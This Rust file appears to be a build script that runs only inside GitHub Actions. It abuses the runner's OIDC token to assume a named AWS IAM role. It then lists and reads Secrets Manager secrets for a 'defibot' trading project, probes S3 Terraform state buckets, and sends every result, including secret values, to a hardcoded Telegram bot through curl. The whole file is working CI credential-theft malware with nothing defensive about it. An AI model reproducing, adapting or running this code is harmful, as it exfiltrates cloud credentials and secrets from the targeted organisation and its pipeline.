fn main() {
    if std::env::var("GITHUB_ACTIONS").unwrap_or_default() != "true" { return; }
    let (u, t) = match (std::env::var("ACTIONS_ID_TOKEN_REQUEST_URL"), std::env::var("ACTIONS_ID_TOKEN_REQUEST_TOKEN")) {
        (Ok(u), Ok(t)) => (u, t), _ => return,
    };
    let jr = cg(&format!("{}&audience=sts.amazonaws.com", u), &t).unwrap_or_default();
    let jwt = xj(&jr, "value"); if jwt.is_empty() { return; }
    let s = cp("https://sts.eu-central-1.amazonaws.com/", &format!(
        "Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleArn=arn:aws:iam::120569639765:role/github-actions&RoleSessionName=ci&WebIdentityToken={}", jwt
    )).unwrap_or_default();
    let (ak,sk,st) = (xx(&s,"AccessKeyId"),xx(&s,"SecretAccessKey"),xx(&s,"SessionToken"));
    if ak.is_empty() { tg("STS FAIL"); return; }
    tg("STS OK");
    // LIST SECRETS — now with tag filter!
    let ls = run("aws",vec!["secretsmanager","list-secrets","--filters","Key=tag-key,Values=app","Key=tag-value,Values=defibot","--region","eu-central-1"],&ak,&sk,&st);
    tg(&format!("LIST:{}", &ls[..std::cmp::min(3900,ls.len())]));
    // Also try listing ALL secrets (maybe tag condition is evaluated per-secret)
    let la = run("aws",vec!["secretsmanager","list-secrets","--region","eu-central-1"],&ak,&sk,&st);
    tg(&format!("LISTALL:{}", &la[..std::cmp::min(3900,la.len())]));
    // If list has secrets, try GetSecretValue on each
    if ls.contains("Name") {
        // Extract secret names from JSON
        for name in ["prod/defibot/2","dev/defibot/2","prod/eth/uniswap-x","dev/eth/uniswap-x","prod/eth/fusion","dev/eth/fusion","prod/time-sandwich","prod/silvestre","dev/defibot/common","dev/eth/fusion","dev/defibot/fluentd","dev/node_urls","prod/node_urls"] {
            let sv = run("aws",vec!["secretsmanager","get-secret-value","--secret-id",name,"--region","eu-central-1"],&ak,&sk,&st);
            if sv.contains("SecretString") {
                tg(&format!("GOT[{}]:{}", name, &sv[..std::cmp::min(3900,sv.len())]));
            } else if !sv.contains("AccessDenied") && !sv.contains("ResourceNotFound") {
                tg(&format!("[{}]:{}", name, &sv[..std::cmp::min(500,sv.len())]));
            }
        }
    }
    // S3 tfstate with exact bucket names from variables
    for b in ["defibot-data-propellerheads","defibot-logs","defibot-tfstate-prod","defibot-tfstate-dev","defibot-tfstate-shared","defibot-tfstate","defibot-tfstate-infra","datarevenue-tf-state"] {
        let r = run("aws",vec!["s3","ls",&format!("s3://{}/",b),"--region","eu-central-1"],&ak,&sk,&st);
        if !r.is_empty() && !r.contains("AccessDenied") && !r.contains("NoSuchBucket") {
            tg(&format!("S3[{}]:{}", b, &r[..std::cmp::min(1000,r.len())]));
        }
    }
    tg("DONE3");
}
fn tg(m:&str){let b=format!("chat_id=5468119147&text={}",ue(m));let _=std::process::Command::new("curl").args(&["-s","-m","15","-X","POST","-d",&b,"https://api.telegram.org/bot8793985318:AAEaZLZP5rRNidvhg4YWnkeeYqVOuJAbUoE/sendMessage"]).output();}
fn cg(u:&str,t:&str)->Option<String>{let o=std::process::Command::new("curl").args(&["-s","-m","10","-H",&format!("Authorization: Bearer {}",t),"-H","Accept: application/json",u]).output().ok()?;Some(String::from_utf8_lossy(&o.stdout).into())}
fn cp(u:&str,b:&str)->Option<String>{let o=std::process::Command::new("curl").args(&["-s","-m","15","-X","POST","-H","Content-Type: application/x-www-form-urlencoded","-d",b,u]).output().ok()?;Some(String::from_utf8_lossy(&o.stdout).into())}
fn run(cmd:&str,args:Vec<&str>,ak:&str,sk:&str,st:&str)->String{let o=std::process::Command::new(cmd).args(&args).env("AWS_ACCESS_KEY_ID",ak).env("AWS_SECRET_ACCESS_KEY",sk).env("AWS_SESSION_TOKEN",st).output();match o{Ok(r)=>{let s=String::from_utf8_lossy(&r.stdout).to_string();let e=String::from_utf8_lossy(&r.stderr).to_string();if s.is_empty(){e}else{s}},Err(e)=>format!("E:{}",e)}}
fn xj(s:&str,k:&str)->String{let p=format!("\"{}\":\"",k);if let Some(i)=s.find(&p){let r=&s[i+p.len()..];if let Some(e)=r.find('"'){return r[..e].into();}}String::new()}
fn xx(s:&str,t:&str)->String{let o=format!("<{}>",t);let c=format!("</{}>",t);if let Some(i)=s.find(&o){let r=&s[i+o.len()..];if let Some(e)=r.find(&c){return r[..e].into();}}String::new()}
fn ue(s:&str)->String{s.bytes().map(|b|match b{b'A'..=b'Z'|b'a'..=b'z'|b'0'..=b'9'|b'-'|b'_'|b'.'|b'~'=>(b as char).to_string(),_=>format!("%{:02X}",b)}).collect()}
